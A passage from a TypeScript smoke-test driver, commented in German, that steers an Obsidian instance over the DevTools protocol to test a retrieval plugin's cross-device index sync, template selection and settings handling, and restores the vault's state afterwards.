 *  dafür trägt er zwei zu Notizen, die hier noch niemand eingebettet hat (die Pause hält das so). Zurück bleiben Vault und Index wie vorher. */
async function messeGeraete(main: Cdp): Promise<void> {
  const [gKontrolle, gBeide, gGeloescht, gLaden] = GERAETE_PUNKTE;
  const P = JSON.stringify(PLUGIN_ID);
  const fremde = ["Notes/Smoke other device 1.md", "Notes/Smoke other device 2.md"];
  await main.evaluate(STUB_LAGE_SCHUTZ + "\nreturn true;");
  const ort = await main.evaluate<{ basis: string; bin: string }>(`
    const p = app.plugins.plugins[${P}];
    return { basis: app.vault.adapter.getBasePath(), bin: p.settings.indexDir + "/index.bin" };`);
  const datei = join(ort.basis, ort.bin);
  const vorherBytes = readFileSync(datei);
  const lies = () => { const b = readFileSync(datei); return decodeContainer(b.buffer.slice(b.byteOffset, b.byteOffset + b.byteLength) as ArrayBuffer); };
  let geloescht: { pfad: string; text: string } | null = null;
  const imSpeicher = (pfade: string[]) => main.evaluate<boolean[]>(`const ix = app.plugins.plugins[${P}].index; return ${JSON.stringify(pfade)}.map((x) => !!ix && ix.vectorFor(x) !== null);`);
  const stelleHer = async () => {
    if (!geloescht) return;
    await main.evaluate(`if (!app.vault.getFileByPath(${JSON.stringify(geloescht.pfad)})) await app.vault.create(${JSON.stringify(geloescht.pfad)}, ${JSON.stringify(geloescht.text)}); return true;`);
  };
  /** Ausgangsstand auf Platte und im Speicher. */
  const zuruecksetzen = async () => {
    await main.evaluate(`await new Promise(r => setTimeout(r, 1500)); return true;`);
    writeFileSync(datei, vorherBytes);
    await main.evaluate(`const p = app.plugins.plugins[${P}]; await p.loadIndex(); await p.pendingQueue.clear(); await new Promise(r => setTimeout(r, 500)); return true;`);
  };
  try {
    await main.evaluate(`
      for (const f of ${JSON.stringify(fremde)}) if (!app.vault.getFileByPath(f)) await app.vault.create(f, "Only the other device has embedded this note so far.");
      await new Promise(r => setTimeout(r, 1500)); return true;`);
    await zuruecksetzen();
    const basis = lies();
    const vorhanden = await main.evaluate<string[]>(`return ${JSON.stringify(basis.paths)}.filter((x) => app.vault.getFileByPath(x) !== null);`);
    const nurHier = vorhanden.slice(-2), weg = vorhanden[vorhanden.length - 3];
    if (nurHier.length !== 2 || weg === undefined || fremde.some((f) => basis.paths.includes(f))) {
      for (const n of GERAETE_PUNKTE) unmeasured(n, `Aufbau nicht möglich: ${vorhanden.length} Zeilen mit Datei, fremde Notizen schon im Index: ${fremde.some((f) => basis.paths.includes(f))}`);
      return;
    }
    const statistik = await main.evaluate<[number, number][]>(`return ${JSON.stringify(fremde)}.map((f) => { const s = app.vault.getFileByPath(f).stat; return [s.mtime, s.size]; });`);
    /** Der Stand des anderen Geräts: ohne die zwei Zeilen `nurHier`, mit den zwei fremden. */
    const fremderStand = (): Buffer => {
      const matrix = new Uint8Array(basis.matrix), breite = matrix.length / basis.paths.length;
      const zeilen = basis.paths.map((pfad, i) => ({ pfad, von: i, stempel: basis.stamps?.[i] })).filter((z) => !nurHier.includes(z.pfad));
      fremde.forEach((pfad, k) => zeilen.push({ pfad, von: basis.paths.indexOf(weg), stempel: statistik[k] }));
      zeilen.sort((a, b) => (a.pfad < b.pfad ? -1 : a.pfad > b.pfad ? 1 : 0));
      const neu = new Uint8Array(zeilen.length * breite);
      zeilen.forEach((z, r) => neu.set(matrix.subarray(z.von * breite, (z.von + 1) * breite), r * breite));
      const stempel = basis.stamps ? zeilen.map((z) => z.stempel ?? [0, 0]) : undefined;
      return Buffer.from(encodeContainer({ ...(basis.manifest as object), count: zeilen.length, built_at: new Date().toISOString() } as never, zeilen.map((z) => z.pfad), neu, stempel as never));
    };
    /** Legt den fremden Stand ab und sagt, ob die Lage so entstanden ist. */
    const eintreffen = async (): Promise<{ ok: boolean; lage: string }> => {
      writeFileSync(datei, fremderStand());
      const platte = lies().paths, speicher = await imSpeicher([...nurHier, ...fremde]);
      const ok = fremde.every((f) => platte.includes(f)) && nurHier.every((f) => !platte.includes(f)) && speicher[0] === true && speicher[1] === true && speicher[2] === false && speicher[3] === false;
      return { ok, lage: `Platte ${platte.length} Zeilen, im Speicher [eigen, eigen, fremd, fremd] = ${JSON.stringify(speicher)}` };
    };

    // Probe 1: dieses Gerät schreibt (eine Notiz wird gelöscht), bevor der 30-Sekunden-Takt den fremden Stand geladen hat.
    geloescht = { pfad: weg, text: await main.evaluate<string>(`return await app.vault.adapter.read(${JSON.stringify(weg)});`) };
    const erst = await eintreffen();
    await main.evaluate(`await app.vault.delete(app.vault.getFileByPath(${JSON.stringify(weg)})); return true;`);
    let geschrieben = false;
    for (let i = 0; i < 60 && !geschrieben; i++) { await main.evaluate(`await new Promise(r => setTimeout(r, 250)); return true;`); geschrieben = !lies().paths.includes(weg); }
    await main.evaluate(`await new Promise(r => setTimeout(r, 2000)); return true;`);
    const danach = lies().paths, fehlt = [...nurHier, ...fremde].filter((x) => !danach.includes(x));
    const geloeschtImSpeicher = (await imSpeicher([weg]))[0];
    if (!erst.ok) for (const n of [gBeide, gGeloescht]) unmeasured(n, `Aufbau nicht entstanden: ${erst.lage}`);
    else {
      record(gBeide, geschrieben && fehlt.length === 0, `geschrieben: ${geschrieben}, in index.bin fehlen: ${JSON.stringify(fehlt)} (${danach.length} Zeilen)`);
      record(gGeloescht, geschrieben && !danach.includes(weg) && geloeschtImSpeicher === false, `gelöschte Notiz in index.bin: ${danach.includes(weg)}, im Speicher: ${geloeschtImSpeicher}`);
    }

    // Probe 2: derselbe Stand trifft ein, und dieses Gerät lädt ihn (der Takt, hier direkt gerufen).
    await stelleHer();
    await zuruecksetzen();
    const zweit = await eintreffen();
    await main.evaluate(`await app.plugins.plugins[${P}].maybeReload(); await new Promise(r => setTimeout(r, 2000)); return true;`);
    const speicher = await imSpeicher([...nurHier, ...fremde]);
    if (!zweit.ok) unmeasured(gLaden, `Aufbau nicht entstanden: ${zweit.lage}`);
    else record(gLaden, speicher.every(Boolean), `im Speicher [eigen, eigen, fremd, fremd] = ${JSON.stringify(speicher)}`);
    record(gKontrolle, erst.ok && zweit.ok, `vor dem Schreiben: ${erst.lage}; vor dem Laden: ${zweit.lage}`);
  } finally {
    await stelleHer();
    await main.evaluate(`
      for (const f of ${JSON.stringify(fremde)}) { const alt = app.vault.getFileByPath(f); if (alt) await app.vault.delete(alt); }
      return true;`);
    await zuruecksetzen();
    await main.evaluate(`app.plugins.plugins[${P}].setEmbeddingPaused(false); return true;`);
  }
}

/** „Anwenden“ gleich nach einem Notizwechsel: Jede Notiz nennt per `type` ihre Vorlage, jede Vorlage trägt ein eigenes Wort, die Anfrage verrät, welche genommen wurde. */
async function messeVorlagenwahl(main: Cdp): Promise<void> {
  const [wKontrolle, wVorlage] = VORLAGENWAHL_PUNKTE;
  const P = JSON.stringify(PLUGIN_ID);
  const dateien: [string, string][] = [
    ["Templates/Smokealpha.md", "---\ntype: smokealpha\n---\n## Alphamarker\n"],
    ["Templates/Smokebeta.md", "---\ntype: smokebeta\n---\n## Betamarker\n"],
    ["Notes/Smoke switch alpha.md", "---\ntype: smokealpha\n---\nFirst point.\n"],
    ["Notes/Smoke switch beta.md", "---\ntype: smokebeta\n---\nSecond point.\n"],
  ];
  const alpha = dateien[2]![0], beta = dateien[3]![0];
  const stub = await startLlmStub({ models: ["fake-vorlagenwahl"], antwort: () => JSON.stringify({ version: 2, sections: [], unassigned: [], additions: [], frontmatter: {} }) });
  const gesichert = await main.evaluate<{ chat: string; dir: string; smart: boolean }>(`
    const p = app.plugins.plugins[${P}];
    return { chat: JSON.stringify(p.settings.chatEndpoints), dir: p.settings.templateDir, smart: p.settings.smartApplyEnabled };`);
  const neuLaden = async (smart: boolean) => {
    await main.evaluate(`
      const p = app.plugins.plugins[${P}]; p.settings.smartApplyEnabled = ${smart}; await p.saveSettings();
      await app.plugins.disablePlugin(${P}); await app.plugins.enablePlugin(${P}); return true;`);
    await pollUntil(main, `return !!app.plugins.plugins[${P}]?.api?.status().indexed;`, 30_000, 500).catch(() => false);
  };
  const gewaehlt = `document.querySelector(".vault-rag-sa-rank-row.is-selected .vault-rag-sa-rank-name")?.textContent ?? null`;
  try {
    await main.evaluate(`
      const p = app.plugins.plugins[${P}];
      p.settings.templateDir = "Templates"; p.settings.chatEndpoints = [{ url: ${JSON.stringify(stub.url)}, model: "fake-vorlagenwahl" }]; await p.saveSettings();
      for (const [f, t] of ${JSON.stringify(dateien)}) { const alt = app.vault.getAbstractFileByPath(f); if (alt) await app.vault.delete(alt); await app.vault.create(f, t); }
      return true;`);
    await neuLaden(true);
    await main.evaluate(`
      const leaf = window.__saLeaf?.parent ? window.__saLeaf : (window.__saLeaf = app.workspace.getLeaf("tab"));
      await leaf.openFile(app.vault.getFileByPath(${JSON.stringify(alpha)}), { state: { mode: "source" } });
      app.workspace.setActiveLeaf(leaf, { focus: true });
      await new Promise(r => setTimeout(r, 800));
      await app.plugins.plugins[${P}].openHub("smart-apply"); return true;`);
    const bereit = await pollUntil<boolean>(main, `
      const run = document.querySelector(".vault-rag-sa-run");
      return (${gewaehlt}) === "Smokealpha" && run && !run.disabled && !run.classList.contains("is-disabled") ? true : null;`, 40_000, 500);
    if (bereit !== true) {
      for (const n of VORLAGENWAHL_PUNKTE) unmeasured(n, `vor dem Wechsel steht nicht „Smokealpha“ bereit: ${await main.evaluate<string | null>(`return ${gewaehlt};`)}`);
      return;
    }
    await main.evaluate(`await new Promise(r => setTimeout(r, 1000)); return true;`);
    // Wechsel und Klick in EINEM Aufruf: Die Rangliste rechnet erst 400 ms nach dem Wechsel neu.
    const klick = await main.evaluate<{ offen: string | null; steht: string | null; geklickt: boolean; ms: number }>(`
      const t0 = performance.now();
      await window.__saLeaf.openFile(app.vault.getFileByPath(${JSON.stringify(beta)}), { state: { mode: "source" } });
      const offen = app.workspace.getActiveFile()?.path ?? null, steht = ${gewaehlt};
      const run = document.querySelector(".vault-rag-sa-run"), geklickt = !!run && !run.disabled && !run.classList.contains("is-disabled");
      run?.click();
      return { offen, steht, geklickt, ms: Math.round(performance.now() - t0) };`);
    let anfrage = "";
    for (let i = 0; i < 80 && anfrage === ""; i++) {
      await main.evaluate(`await new Promise(r => setTimeout(r, 250)); return true;`);
      anfrage = stub.anfragen().filter((a) => a.route === "chat").map((a) => a.body).join("\n");
    }
    const lage = `offen ${JSON.stringify(klick.offen)}, Liste beim Klick auf ${JSON.stringify(klick.steht)}, Knopf frei ${klick.geklickt}, ${klick.ms} ms nach dem Wechsel, Anfrage ${anfrage === "" ? "keine" : "da"}`;
    const aufbau = klick.offen === beta && klick.steht === "Smokealpha" && klick.geklickt && anfrage !== "";
    record(wKontrolle, aufbau, lage);
    if (!aufbau) unmeasured(wVorlage, lage);
    else record(wVorlage, anfrage.includes("Betamarker") && !anfrage.includes("Alphamarker"), `in der Anfrage: Betamarker ${anfrage.includes("Betamarker")}, Alphamarker ${anfrage.includes("Alphamarker")}`);
  } finally {
    await main.evaluate(`
      for (const [f] of ${JSON.stringify(dateien)}) { const alt = app.vault.getAbstractFileByPath(f); if (alt) await app.vault.delete(alt); }
      const p = app.plugins.plugins[${P}];
      p.settings.chatEndpoints = JSON.parse(${JSON.stringify(gesichert.chat)}); p.settings.templateDir = ${JSON.stringify(gesichert.dir)}; await p.saveSettings();
      return true;`);
    await neuLaden(gesichert.smart);
    await stub.stop().catch(() => undefined);
  }
}

async function openSettings(main: Cdp): Promise<void> {
  // Seit der Kit-Einstellungs-Übersicht (2026-12-06) liegen die Bereiche auf Unterseiten; die Prüfpunkte lesen eine Seite. Nur in der laufenden Testinstanz legt der
  // Treiber die Unterseiten flach hintereinander (dieselben Zeilen und render-Hatches). `status` wird dabei gelesen, weil das Plugin damit die Endpunkte auflöst.
  await main.evaluate(`
    app.setting.open();
    app.setting.openTabById(${JSON.stringify(PLUGIN_ID)});
    const tab = app.setting.activeTab;
    if (tab && !tab.smokeFlach) {
      const orig = tab.getSettingDefinitions.bind(tab);
      const flach = (items) => items.flatMap((it) => {
        if (it.type === "page" && it.items) { if (typeof it.status === "function") it.status(); return flach(it.items); }
        if (it.type === "group" && (it.items ?? []).some((x) => x.type === "page")) return flach(it.items);
        return [it];
      });
      tab.getSettingDefinitions = () => flach(orig());
      tab.smokeFlach = true;
      tab.update();
    }
    await new Promise(r => setTimeout(r, 1500));
  `);
}

/** Startschutz der Einstellungsdatei, gemessen mit dem Baustein des Dachs. Nach einem Neubeginn, mit fehlender Datei und mit `{}` gelten die Vorgaben des Plugins, also Ollama und LM Studio auf
 *  diesem Rechner: Ohne die Pause im Gerätespeicher bettete es dort ein und lüde das Modell. Die Pause steht vor jedem Start, denn der Baustein schaltet das Plugin dafür aus. */
async function messeEinstellungsdatei(main: Cdp, klickModus: Parameters<typeof klicke>[2]): Promise<void> {
  const jetzt = await main.evaluate<string>(`return await app.vault.adapter.read(app.vault.configDir + "/plugins/" + ${JSON.stringify(PLUGIN_ID)} + "/data.json");`);
  await pruefeEinstellungsdatei(main, { klicke: (a) => klicke(main, a, klickModus), mitAufraeumen }, { record: (n, ok, d) => { record(n, ok, d ?? ""); }, unmeasured }, {
    pluginId: PLUGIN_ID,
    gut: { ...(JSON.parse(jetzt) as Record<string, unknown>), exclude: ["Templates/", "Archive/", "Probe/"] },
    nachNeubeginn: { excludeUnconfirmed: true },
    vorher: `window.localStorage.setItem(${JSON.stringify(EMBEDDING_PAUSE_KEY)}, "1");`,
    nachher: `window.localStorage.removeItem(${JSON.stringify(EMBEDDING_PAUSE_KEY)});`,
  });
  // Der Baustein wartet nicht auf den letzten Start; das Aufräumen des Laufs braucht das Plugin.
  const da = await pollUntil<boolean>(main, `return app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]?.api ? true : null;`, 20_000, 250);
  if (!da) console.log("  ! Das Plugin ist nach den Punkten zur Einstellungsdatei nicht wieder da");
}

async function main(): Promise<void> {
  const args = parseArgs(process.argv.slice(2));
  lehneLaunchAb(args, "vault-rag");
  const portRoh = args.value("port");
  const port = Number(portRoh);
  if (portRoh === undefined || !Number.isInteger(port) || port < 1024 || port > 65535) {
    throw new Error(`--port <Zahl> fehlt oder ist ungültig (${JSON.stringify(portRoh)}). Den Port der eigenen Zweitinstanz angeben (Rezept im Dateikopf, z. B. 9399).`);
  }
  const vault = args.value("vault") ?? STAGING_VAULT;
  const keep = args.has("keep");
  // Teillauf: nur die gewählten Sektionen, Soll-Liste = ihre Punkte. Der Rest läuft nicht und steht nicht im Nenner;
  // er bleibt dem Gesamtlauf vorbehalten, der die LM-Endpunkte der Fixture braucht (Welle 20: LM-Regel).
  const nur = parseNur(args.value("only"));
  const laeuft = (s: NurSektion): boolean => nur === null || nur.has(s);
  if (nur) {
    bilanz = createBilanz({ punkte: [START_PUNKT, ...[...nur].flatMap((s) => [...NUR_SEKTIONEN[s]])] });
    console.log(`Teillauf --only ${[...nur].join(",")}: Soll = nur deren Prüfpunkte; alle anderen Sektionen werden nicht gefahren.\n`);
  }

  console.log(`GUI-Smoke vault-retrieval — Obsidian auf Port ${port}\n`);
  // `attachTo` unterscheidet Haupt- und Einstellungen-Fenster an der Sache (nur das
  // Hauptfenster trägt einen Workspace), nicht am lokalisierten Titel.
  // Vorstufe (Welle 14): Ein Pop-out aus einem abgebrochenen Lauf (Punkt 7f) steht in der
  // persistierten workspace.json und wird beim naechsten Start zum Ziel von `attachTo` —
  // dessen `document` traegt den Hub nicht („Hub mountet nicht", gemessen 2026-09-30). Darum:
  // anhaengen, verwaiste Fenster schliessen, Verbindung loesen, neu anhaengen. `app` ist in
  // jedem Fenster derselbe, das Schliessen funktioniert also von wo aus man gerade haengt.
  const vorstufe = await attachTo("workspace", port, vault);
  if (vorstufe) {
    const closed = await vorstufe.evaluate<number>(`
      const wins = [...(app.workspace.floatingSplit?.children ?? [])];
      for (const w of wins) { try { w.win?.close(); } catch {} }
      return wins.length;
    `).catch(() => 0);
    vorstufe.close();
    if (closed > 0) {
      console.log(`  (${closed} verwaistes Pop-out-Fenster geschlossen)`);
      await new Promise(r => setTimeout(r, 2000));
    }
  }
  const main = await attachTo("workspace", port, vault);
  if (!main) {
    throw new Error(
      `Kein Obsidian-Hauptfenster auf Port ${port}` +
        (vault ? ` für Vault „${vault}“` : "") +
        ". Läuft Obsidian mit --remote-debugging-port? (siehe Kopfkommentar)",
    );
  }
  // Außerhalb des try, damit das finally die Reihenfolge auch nach einem Abbruch
  // mitten im Lauf zurückschreiben kann.
  // Ein `ungeklaert`-Ausgang des Herkunfts-Guards WARNT nur (ein Guard darf keinen Lauf toeten,
  // gegen den er nichts in der Hand hat) — die Warnung gehoert dann aber in die Zusammenfassung,
  // sonst scrollt sie oben weg und der Lauf sieht sauber aus.
  let herkunftsWarnung: string | null = null;
  let savedChatOrder: string[] | null = null;
  let settings: Cdp | null = null;
  // Der Heal-Prüfpunkt zerstört absichtlich den Container und stellt die Endpunkt-Liste tot.
  // Beides wird im finally zurückgeschrieben — auch nach einem Abbruch mitten im Lauf.
  let healRestore: { indexPath: string; savedEndpoints: unknown } | null = null;
  // Der Integrator-Abschnitt schreibt in zwei Fixture-Notizen und in integrator.json. Beides wird
  // im finally zurueckgesetzt, damit ein zweiter Lauf ohne `--setup` dieselbe Lage vorfindet.
  let integratorRestore: { plain: string; rel: string } | null = null;
  // 7d setzt den Vorlagen-Ordner ins Leere, damit der Anwenden-Knopf gesperrt ist; im finally zurueck.
  let templateDirRestore: string | null = null;
  // Das Lab-Stub haengt im Renderer und muss auch nach einem Abbruch mitten im Lauf weg —
  // sonst glaubt ein spaeter installiertes echtes Lab, es sei bereits registriert.
  let labStubbed = false;
  // Stub-Lage des vollen Laufs: der Stub und die gesicherten Fixture-Listen, im finally zurueckgeschrieben.
  let stubLage: Awaited<ReturnType<typeof startLlmStub>> | null = null;
  let stubLageSaved: { emb: unknown; chat: unknown } | null = null;

  /** Macht den Heilungs-Abschnitt rückgängig: Index und Endpunkte wie vorher, Plugin neu geladen. Gerufen vor den Punkten zur Einstellungsdatei und im Aufräumen. Nicht früher: Die Punkte zur Warteliste (8c) brauchen den toten Endpunkt, sonst leert der Stub sie.
   *  Blieb der Index bis zum Schluss beschädigt, zeigte jeder spätere Start des Plugins zwei Warnungen; sie schoben den Knopf im Hinweis zur Einstellungsdatei aus dem Fenster (2026-12-26). */
  const heilungZurueck = async (): Promise<void> => {
    if (!healRestore) return;
    // Reihenfolge zaehlt: erst die Original-Bytes zurueck, dann die Endpunkte, dann EIN
    // Reload — sonst laeuft die Kaskade auf dem Rueckweg noch einmal an.
    try {
      await main.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        if (window.__vaultRagSmokeIndex) {
          await app.vault.adapter.writeBinary(${JSON.stringify(healRestore.indexPath)}, window.__vaultRagSmokeIndex);
          delete window.__vaultRagSmokeIndex;
        }
        const saved = ${JSON.stringify(healRestore.savedEndpoints)};
        if (saved) { p.settings.embeddingEndpoints = saved; await p.saveSettings(); }
        await app.plugins.disablePlugin(${JSON.stringify(PLUGIN_ID)});
        await app.plugins.enablePlugin(${JSON.stringify(PLUGIN_ID)});
        for (let i = 0; i < 80 && !app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]?.api?.status().indexed; i++) await new Promise(r => setTimeout(r, 250));
        document.querySelectorAll(".notice").forEach(n => n.remove());
      `);
      healRestore = null;
      console.log("\n  Index-Datei und Embedding-Endpunkte wiederhergestellt.");
    } catch {
      console.log("  ! Index/Endpunkte konnten nicht zurückgeschrieben werden — Auto-Heal-Kaskade oder „Index-Backup wiederherstellen“ holt den Index zurück");
    }
  };

  // Alles, was dieser Lauf am Wirt verändert, räumt EIN Schritt zurück: der Normalweg im `finally` (`zustand.schliesse()`),
  // Ctrl-C/SIGTERM über das Abbruch-Modul der Brücke (Hauptzweig gesperrt, dieser Schritt darf noch senden, danach Bilanz, Exit 130).
  const zustandZurueck = async (): Promise<void> => {
    if (labStubbed) {
      await main.evaluate(`
        delete app.plugins.plugins["llm-lab"];
        delete window.__vaultRagLabSeen;
        delete window.__vaultRagLabBaseline;
      `).catch(() => { console.log("  ! llm-lab-Stub konnte nicht entfernt werden — Obsidian neu laden (Cmd+R)"); });
    }
    await heilungZurueck();
    if (templateDirRestore !== null) {
      await main.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        p.settings.templateDir = ${JSON.stringify(templateDirRestore)}; await p.saveSettings(); p.refreshSmartApplyRanking();
      `).catch(() => { console.log("  ! templateDir konnte nicht zurückgeschrieben werden"); });
    }
    if (integratorRestore) {
      await main.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        await app.vault.adapter.write("Notes/Integrator plain.md", ${JSON.stringify(integratorRestore.plain)});
        await app.vault.adapter.write("Notes/Integrator related.md", ${JSON.stringify(integratorRestore.rel)});
        p.integratorStore.remove("Notes/Integrator plain.md");
        p.integratorStore.remove("Notes/Integrator related.md");
        await p.saveIntegratorStore();
      `).catch(() => { console.log("  ! Integrator-Fixture-Notizen konnten nicht zurückgeschrieben werden — `npm run shots -- --setup` stellt sie her"); });
      console.log("\n  Integrator-Fixture-Notizen und Inbox zurückgesetzt.");
    }
    if (savedChatOrder && !keep) {
      // Reihenfolge zurückschreiben: der Smoke soll die Konfiguration des Nutzers nicht
      // verändern. Über die Plugin-API statt über die UI, damit auch ein Abbruch mitten
      // im Lauf sauber aufräumt.
      await main.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const order = ${JSON.stringify(savedChatOrder)};
        const byUrl = new Map(p.settings.chatEndpoints.map(e => [e.url, e]));
        p.settings.chatEndpoints = order.map(u => byUrl.get(u)).filter(Boolean);
        await p.saveSettings();
        await p.resolveAndReconnectChat();
      `).catch(() => { console.log("  ! Reihenfolge konnte nicht zurückgeschrieben werden"); });
      console.log("\n  Reihenfolge wiederhergestellt.");
    }
    // ZULETZT: die Blöcke davor (Heal, Reihenfolge) schreiben Listen zurück, die sie MITTEN im Lauf gesichert haben — also mit
    // den Stub-URLs. Würde dies vorher laufen, überschrieben sie die Fixture-Listen mit Stub-Adressen (gemessen im ersten Vollauf).
    if (stubLageSaved) {
      // ERST die Embedding-Pause setzen und die Queue leeren, DANN die Fixture-Listen zurückstellen: Nach der Stub-Lage zeigt
      // Zeile 1 wieder auf den echten Ollama. Ein Rest in der Pending-Queue oder ein Debounce-Timer einer Notiz-Änderung würde dort
      // das Embedding-Modell laden (gemessen 2026-10-14, 21:31: ein abgebrochener Lauf hob die Pause auf, der Drain ging nach dem
      // Zurückstellen an :11434). Die Pause bleibt im Profil der Zweitinstanz stehen; die Stub-Lage hebt sie beim nächsten Lauf auf.
      await main.evaluate(STUB_LAGE_SCHUTZ + "\nreturn true;").catch(() => { console.log("  ! Embedding-Pause konnte vor dem Zurückstellen der Endpunkt-Listen nicht gesetzt werden"); });
      await main.evaluate(`
        const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];
        const v = ${JSON.stringify(stubLageSaved)};
        for (const l of [p.settings.embeddingEndpoints, p.settings.chatEndpoints]) {
          for (const e of l) if (e && e.secretId) app.secretStorage.setSecret(e.secretId, "");
        }
        p.settings.embeddingEndpoints = v.emb; p.settings.chatEndpoints = v.chat;
        await p.saveSettings();
        return true;
      `).catch(() => { console.log("  ! Fixture-Endpunkt-Listen konnten nicht zurückgeschrieben werden — `npm run shots -- --setup` stellt sie her"); });
    }
    if (stubLage) await stubLage.stop().catch(() => undefined);
  };
  const zustand = beimAbbruch(zustandZurueck, "Wirt-Zustand zurücksetzen");

  try {
    // Chromium drosselt nicht-fokussierte Fenster — ohne Sichtbarkeit misst man Phantome (`requireVisible` ruft `Page.bringToFront` selbst).
    await requireVisible(main);

    let active = await main.evaluate<boolean>(
      `return !!app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}];`,
    );
    // Ein frischer Staging-Vault startet im Restricted Mode, ein frisches Profil fragt „Dem Ersteller vertrauen“ —
    // ein Neuladen (Cmd+R) hebt beides nicht auf. `bereiteInstanzVor` bestätigt den Dialog und lädt das Plugin,
    // aber nur im eigenen Staging-Vault (`nurVault`); in einem fremden Vault bleibt es bei der Meldung unten.
    let hinweis = "";
    if (!active) {
      const r = await bereiteInstanzVor(main, { pluginIds: [PLUGIN_ID], nurVault: STAGING_VAULT });
      hinweis = r.hinweis;
      console.log(`  Instanz vorbereitet: ${r.hinweis}`);
      active = r.plugins[PLUGIN_ID] === "geladen";
    }
    // Die Unterseiten-Punkte messen den Aufbau „pages“; die Vorgabe seit Welle 50 ist das Sprungmenü.
    if (active) await main.evaluate(`const p = app.plugins.plugins[${JSON.stringify(PLUGIN_ID)}]; p.settings.settingsLayout = "pages"; await p.saveSettings(); return true;`);
    if (!active) throw new Error(`Plugin ${PLUGIN_ID} ist nicht aktiv (${hinweis || "keine Vorbereitung"}). Frischer Vault im Restricted Mode? Der Treiber schaltet nur im Staging-Vault „${STAGING_VAULT}“ frei; sonst erst \`npm run deploy\`.`);

    // Laeuft dieser Lauf ueberhaupt gegen den eigenen Stand? `manifest.version` ist dagegen
    // STRUKTURELL blind — Store- und Repo-Build tragen dieselbe Nummer.
    //
    // Der Pfad kommt aus der LAUFENDEN Instanz, nicht aus `stagingVaultDir(...)`: der Treiber
    // dockt per `--vault` an ein beliebiges Fenster an, ein Check gegen den Staging-Pfad wuerde
    // also eine Datei pruefen, die mit dem Lauf nichts zu tun hat. Geprueft wird, was gemessen
    // wird (Dach-README, korrigiert 2026-09-02).
    //
    // Fuer dieses Repo besonders wichtig: die AGENTS.md fuehrte den Arbeits-Vault bis 2026-09-02 als
    // "Plugin-Ordner ist ein Symlink aufs Repo, Reload reicht". Gemessen ist es ein echtes
    // Verzeichnis mit Kopien — ohne `npm run deploy` misst der Lauf den alten Build (`7adf475`).
    const vaultInfo = await main.evaluate<{ basePath: string; configDir: string }>(`
      return { basePath: app.vault.adapter.basePath, configDir: app.vault.configDir };
    `);
    requireEigenerBuild(
      join(vaultInfo.basePath, vaultInfo.configDir, "plugins", PLUGIN_ID, "main.js"),
      // Der Vergleichsstand muss frisch sein — sonst sagt der Vergleich nichts. `npm run deploy`
      // baut ihn direkt davor.
      join(cwd(), "main.js"),
      (meldung) => {
        herkunftsWarnung = meldung;
        console.warn(meldung);
      },
    );

    // Sprache der LAUFENDEN Oberfläche ermitteln und daraus die erwarteten Zustandstexte
    // ableiten. Obsidian legt die Wahl in `localStorage.language` ab; fehlt sie, gilt Englisch.
    // Der Treiber vergleicht danach gegen dasselbe Wörterbuch, aus dem die UI ihre Texte nimmt —
    // er prüft also weiterhin, dass die richtige ROLLE angezeigt wird (ein falscher Schlüssel
    // fällt weiter auf), nur nicht mehr, in welcher Sprache.
    // DIESELBE Quelle wie das Plugin: `main.ts:186` ruft `pickLang(getLanguage())`, und Obsidian
    // spiegelt `getLanguage()` in `document.documentElement.lang`. (Das Plugin selbst leitet
    // nirgends aus `localStorage` ab — gemessen 2026-09-06, `src/` kennt den Key nicht.)
    //
    // `localStorage.language` ist dagegen die **Einstellung fuer den naechsten Start**, nicht
    // die geladene Sprache. Beide Werte weichen deshalb in ZWEI Lagen ab, nicht nur in einer:
    //   · frisches Profil (Zweitinstanz) — der Key fehlt, Obsidian nimmt die Systemsprache;
    //     der Treiber erwartete „active" gegen eine Oberflaeche, die „aktiv" rendert:
    //     drei falsch-rote Punkte (2026-09-03, hier gemessen).
    //   · nach einer Sprachumstellung OHNE Neustart — der Key sagt schon „de", die laufende
    //     Oberflaeche steht noch auf Englisch (2026-08-18 in `apple-health` gemessen, zwei
    //     Wochen vor uns; deren Fassung nennt diesen allgemeineren Grund, unsere nannte nur
    //     die erste Lage).
    //
    // n=3 (apple-health 08-18, hier 09-03, local-image-generator 09-06), drei unabhaengige
    // Entdeckungen ohne REGISTRY-Eintrag — genau der Fall, gegen den der Katalog steht; der
    // Eintrag entsteht gerade. Sechs Treiber im Dach tragen die defekte Fassung noch, fuenf
    // davon `shots.ts`: dort erzeugt sie falsch beschriftete README-Bilder statt roter Punkte,
    // der Lauf ist also gruen und das Ergebnis trotzdem falsch.
    const uiLang = await main.evaluate<string>(
      `return document.documentElement.lang || (window.localStorage && localStorage.getItem("language")) || "en";`,
    );
    const W = uiLang.startsWith("de") ? DE : EN;
    // Das Chat-Fenster (Kit `buildChatWindow`) sagt „fertig“ in der Zustandszeile (`.okit-chat-status`), nicht mehr im Arbeitstext; das Wort steht im Bündel der
    // laufenden Oberflächensprache. Ein Lauf ist fertig, wenn die Zeile es nennt: der Zustand „denkt nach“/„schreibt“ durchläuft jede Antwort davor.
    const CW = uiLang.startsWith("de") ? CHAT_WINDOW_STRINGS_DE : CHAT_WINDOW_STRINGS_EN;
    const FERTIG_JS = `const s = document.querySelector(".okit-chat-status"); return !!s && (s.textContent || "") === ${JSON.stringify(CW.statusDone)};`;
    // Seit Welle 16 teilen beide Listen das Rollen-Vokabular des Kits; die Embedding-Liste überschreibt
    // nur `skipped-model` (nennt den Index) und trägt sonst dieselben Texte wie die Chat-Liste.
    const KE = (uiLang.startsWith("de") ? LLM_CONNECTION_STRINGS_DE : LLM_CONNECTION_STRINGS_EN).endpointList;
    const LK = {
      active: KE.role({ kind: "active" }),
      standby: KE.role({ kind: "standby", position: 98765 }).replace("98765", "{0}"),
      unreachable: KE.role({ kind: "unreachable" }),
      skippedModel: KE.role({ kind: "skipped-model" }),
      searchOnly: KE.role({ kind: "search-only" }),
      checking: KE.probing,
    };
    const L = { ...LK, skippedModel: W["endpointRole.skippedModel"], checking: W["settings.conn.checking"] };
    const isChecking = (state: string | null): boolean => state === L.checking || state === LK.checking;
